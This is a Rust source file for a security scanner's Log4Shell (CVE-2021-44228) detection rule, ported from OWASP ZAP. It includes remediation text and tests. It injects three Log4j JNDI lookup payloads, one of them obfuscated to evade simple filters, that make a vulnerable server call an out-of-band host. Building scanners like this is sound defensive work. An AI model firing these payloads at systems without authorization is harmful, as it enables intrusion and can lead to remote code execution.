//! Log4Shell (CVE-2021-44228), out-of-band.
//!
//! Ported from OWASP ZAP's `Log4ShellScanRule` (zap-extensions `ascanrules`,
//! plugin 40043, Apache-2.0). Injects a Log4j JNDI lookup whose host is a unique
//! out-of-band callback target into each insertion point. A vulnerable
//! application that logs the value resolves and connects to the host; the
//! callback (a DNS or LDAP lookup to the unique name) is proof. Needs OAST
//! configured; does nothing otherwise, and a late callback is caught by the
//! scan's end-of-scan sweep.

use oxytalon_model::{Confidence, Severity};

use super::super::common::param_oob_check;
use crate::oast::OastProbe;
use crate::probe::BoxFuture;
use crate::rule::{ActiveRule, AlertDef, Category, Cx, RuleScope};

static ALERT: AlertDef = AlertDef {
    alert_ref: "40043",
    name: "Log4Shell (CVE-2021-44228)",
    severity: Severity::High,
    confidence: Confidence::High,
    cwe: 117,
    wasc: 20,
    description: "The application logs this value with a vulnerable version of Apache Log4j 2, which expands a JNDI \
        lookup in the logged text and connects to an attacker-controlled server (CVE-2021-44228, \"Log4Shell\"). \
        That can be escalated to remote code execution.",
    solution: "Upgrade Log4j to 2.17.1 or later (or the patched release for your branch). As a stop-gap, remove the \
        JndiLookup class from the classpath. Treat all logged user input as untrusted.",
    references: &[
        "https://logging.apache.org/log4j/2.x/security.html",
        "https://nvd.nist.gov/vuln/detail/CVE-2021-44228",
    ],
};

static ALERTS: [&AlertDef; 1] = [&ALERT];

/// ZAP's two attack patterns plus a lower-case obfuscation that slips past
/// naive `${jndi:` filters. `{host}` is the unique callback host.
fn payloads(probe: &OastProbe) -> Vec<String> {
    let h = &probe.host;
    vec![
        format!("${{jndi:ldap://{h}/o}}"),
        format!("${{jndi:dns://{h}/o}}"),
        format!("${{${{lower:j}}ndi:${{lower:l}}dap://{h}/o}}"),
    ]
}

async fn scan(cx: &Cx<'_>) {
    param_oob_check(
        cx,
        &ALERT,
        payloads,
        "A Log4j JNDI lookup pointing at an out-of-band host was injected into this insertion point.",
        false,
    )
    .await;
}

pub struct Log4Shell;

impl ActiveRule for Log4Shell {
    fn id(&self) -> &'static str {
        "active/log4shell"
    }
    fn name(&self) -> &'static str {
        "Log4Shell (CVE-2021-44228)"
    }
    fn zap_plugin_id(&self) -> u32 {
        40043
    }
    fn cwe(&self) -> u32 {
        117
    }
    fn wasc(&self) -> u32 {
        20
    }
    fn category(&self) -> Category {
        Category::Injection
    }
    fn alerts(&self) -> &'static [&'static AlertDef] {
        &ALERTS
    }
    fn scope(&self) -> RuleScope {
        RuleScope::Param
    }
    fn needs_oast(&self) -> bool {
        true
    }
    fn scan<'a>(&'a self, cx: &'a Cx<'a>) -> BoxFuture<'a, ()> {
        Box::pin(scan(cx))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rules::oob_testkit::run_param_oob;

    #[tokio::test]
    async fn callback_is_reported_and_payload_sent() {
        let (findings, watches, sent) = run_param_oob(&Log4Shell, "/s?q=1", true).await;
        assert_eq!(findings.len(), 1);
        assert!(watches.is_empty());
        assert_eq!(findings[0].param.as_deref(), Some("query:q"));
        assert!(sent.iter().any(|s| s.contains("jndi:ldap://")), "{sent:?}");
    }

    #[tokio::test]
    async fn no_callback_leaves_a_watch() {
        let (findings, watches, _) = run_param_oob(&Log4Shell, "/s?q=1", false).await;
        assert!(findings.is_empty());
        assert_eq!(watches.len(), 1);
    }
}
